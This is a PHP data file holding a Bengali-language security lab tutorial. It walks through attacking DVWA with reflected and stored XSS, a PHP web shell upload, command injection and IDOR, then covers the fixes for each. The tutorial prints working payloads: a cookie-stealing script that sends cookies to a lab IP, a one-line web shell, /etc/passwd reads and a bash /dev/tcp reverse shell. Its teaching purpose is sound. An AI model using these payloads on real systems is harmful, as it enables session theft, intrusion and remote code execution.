<?php
return [
    'title'   => 'Cyber Security Lab 9: Web Hacking 2 – XSS, File Upload, Command Injection ও Broken Access Control',
    'cat'     => 'security',
    'date'    => '2026-11-01',
    'level'   => 'Intermediate',
    'time'    => '70 min lab',
    'image'   => '/images/blog/sec-lab-09-web-xss-upload-command-injection.svg',
    'summary' => 'DVWA-তে reflected/stored XSS, malicious file upload দিয়ে web shell, command injection দিয়ে RCE, IDOR (broken access control), এবং প্রতিটার সঠিক প্রতিরোধ (output encoding, CSP, upload validation, input sanitisation, access check)। নিজের lab-এ।',
    'lab'     => <<<'LAB'
@overview
Lab 8-এ SQLi। এই lab-এ আরও চারটা সাধারণ web দুর্বলতা, যেগুলো প্রায়ই সরাসরি **full compromise** (web shell/RCE) দেয়।

দুর্বলতা | OWASP | ঝুঁকি
XSS | A03 Injection | session চুরি, defacement, keylog
File upload | A04/A05 | web shell → RCE
Command injection | A03 | সরাসরি OS command → RCE
IDOR | A01 Broken Access Control | অন্যের data

> warn: শুধু নিজের lab-এর DVWA/Mutillidae-তে। Reverse shell/web shell শুধু আপনার isolated VM-এ (Lab 5)।

@scenario
Lab 8-এর DVWA (Security = Low)। লক্ষ্য: XSS দিয়ে cookie চুরির প্রমাণ, upload দিয়ে PHP web shell, command injection দিয়ে OS command, IDOR দিয়ে অন্যের data – তারপর প্রতিটার fix।

@objectives
- Reflected ও stored XSS
- XSS দিয়ে impact (cookie)
- Malicious file upload ও web shell
- Command injection ও reverse shell
- IDOR / broken access control
- প্রতিটার প্রতিরোধ

@requirements
- Lab 8-এর setup (Kali, DVWA, Burp)
- netcat (Kali-তে)

@topology
XSS / upload / command injection → DVWA → reverse shell (www-data)। (উপরের diagram)

@table
দুর্বলতা | payload (DVWA Low) | ফল
Reflected XSS | `<script>alert(1)</script>` | JS চলে
Stored XSS | guestbook-এ script | প্রতি visitor-এ চলে
Upload | shell.php | web shell
Command inj | `127.0.0.1; id` | OS command
IDOR | ?user_id=2 | অন্যের profile

@step Reflected ও stored XSS
#purpose
User-এর input page-এ ফেরত এসে browser-এ JS হিসেবে চলে কিনা।
#config
[[term title="XSS payloads (DVWA)"]]
Reflected (XSS reflected box):
  <script>alert(document.domain)</script>
  <img src=x onerror=alert(1)>
Stored (XSS stored / guestbook message):
  <script>alert('stored')</script>
Impact (cookie theft demo – your lab only):
  <script>new Image().src='http://192.168.56.10:8000/c?'+document.cookie</script>
[[/term]]
Kali-তে `python3 -m http.server 8000` চালিয়ে দেখুন cookie আসে কিনা।
#explain
- **Reflected**: payload URL/form-এ, শুধু যাকে link পাঠানো হয় তার কাছে চলে (phishing)।
- **Stored**: database-এ জমা, প্রতি visitor-এ চলে (বেশি বিপজ্জনক)।
- httpOnly cookie JS পড়তে পারে না (একটা defence)।
#expected
JS চলে; stored সবার কাছে।

@step File upload → web shell
#purpose
Server ভুলভাবে file গ্রহণ করলে PHP shell চালানো যায়।
#config
`shell.php`:
<pre class="code"><code>&lt;?php system($_GET['cmd']); ?&gt;</code></pre>
[[term title="Upload and use"]]
DVWA → Upload → shell.php (Low: কোনো check নেই)
$ curl "http://192.168.56.20/dvwa/hackable/uploads/shell.php?cmd=id"
uid=33(www-data) gid=33(www-data)
[[/term]]
#explain
Server-side execution + ভুল validation = RCE। Medium-এ MIME check (bypass করা যায়), High-এ extension+content check।
#expected
Web shell OS command চালায়।

@step Command injection → reverse shell
#purpose
Input সরাসরি OS command-এ গেলে।
#config
[[term title="Command injection"]]
DVWA → Command Injection → ping box:
  127.0.0.1; id
  127.0.0.1 && cat /etc/passwd
  127.0.0.1; whoami
Reverse shell (Kali listener first):
  Kali:  nc -lvnp 4444
  box:   127.0.0.1; bash -c 'bash -i >& /dev/tcp/192.168.56.10/4444 0>&1'
[[/term]]
#explain
App `ping <input>` চালায়; `;`/`&&`/`|` দিয়ে দ্বিতীয় command যোগ করা যায়। Reverse shell victim থেকে Kali-তে connect করে – full interactive shell (www-data হিসেবে), তারপর privilege escalation (Lab 13)।
#expected
Kali-তে reverse shell (www-data)।

@step IDOR / broken access control
#purpose
URL/parameter বদলে অন্যের data – কোনো injection ছাড়াই।
#config
[[term title="IDOR"]]
URL:  /profile?user_id=1   → নিজের
Change to:  /profile?user_id=2   → অন্যের profile (access check নেই)
Burp Intruder দিয়ে user_id 1..1000 scan
[[/term]]
#explain
Broken access control (OWASP A01, এখন #1): app যাচাই করে না আপনি ঐ data-র মালিক কিনা। API-তে খুব সাধারণ (`/api/orders/1234`)। Path traversal (`../../etc/passwd`)-ও এই শ্রেণির।
#expected
অন্যের data দেখা যায়।

@step প্রতিটার প্রতিরোধ
#purpose
Attack শেখার আসল লক্ষ্য।
#config
দুর্বলতা | সঠিক fix
XSS | **output encoding** (context অনুযায়ী HTML/JS/URL escape), CSP header, httpOnly cookie, framework auto-escape
File upload | extension **whitelist**, content/MIME যাচাই, uploads folder-এ execute বন্ধ, নাম randomise, web root-এর বাইরে রাখা
Command injection | OS command এড়ান; বাধ্য হলে argument array (shell নয়), input whitelist
IDOR | প্রতিটা request-এ **ownership/authorisation check** (এই user কি এই object-এর মালিক?)
#explain
মূল নীতি: **input কখনো বিশ্বাস নয়; output সঠিক context-এ encode; প্রতিটা action-এ authorise।** DVWA High-এ এগুলো দেখুন।
#expected
Fix-এর পরে payload ব্যর্থ।

@verify
- Reflected ও stored XSS চলে, cookie demo আসে।
- Web shell ও reverse shell কাজ করে।
- IDOR-এ অন্যের data।
- High security-তে সব ব্যর্থ।

@trouble
Problem | Cause | Fix
XSS চলে না | browser XSS filter/CSP | DVWA Low, context ঠিক
Upload reject | Medium/High check | Low, বা bypass শিখুন
Reverse shell আসে না | listener/firewall | nc -lvnp আগে, IP ঠিক
IDOR কাজ করে | এটাই দুর্বলতা | fix: access check
www-data সীমিত | স্বাভাবিক | Lab 13 privesc

@summary
XSS (reflected ও stored), malicious upload → web shell, command injection → reverse shell, এবং IDOR হাতে চালিয়ে প্রতিটার impact দেখলাম এবং output encoding, upload validation, input handling ও access control দিয়ে সঠিক প্রতিরোধ শিখলাম – নিজের lab-এ।

@outcomes
- চারটা সাধারণ web দুর্বলতা exploit করতে পারবেন
- RCE কীভাবে ঘটে বুঝবেন
- Broken access control চিনতে পারবেন
- প্রতিটার সঠিক fix লিখতে পারবেন

@practice
1. Stored XSS দিয়ে একটা keylogger demo বানান (lab-এ)।
2. Upload-এর Medium/High bypass (double extension, magic bytes) চেষ্টা করুন।
3. একটা API-তে IDOR scan করে Burp Intruder-এর ফল বিশ্লেষণ করুন।

@seo
description: Cyber Security Lab 9 বাংলায়: web hacking XSS reflected stored, file upload web shell, command injection reverse shell, IDOR broken access control ও প্রতিরোধ – ethical hacking হাতে-কলমে নিজের lab-এ।
keywords: XSS bangla, web shell upload, command injection, reverse shell, IDOR, broken access control, web application hacking
LAB,
];
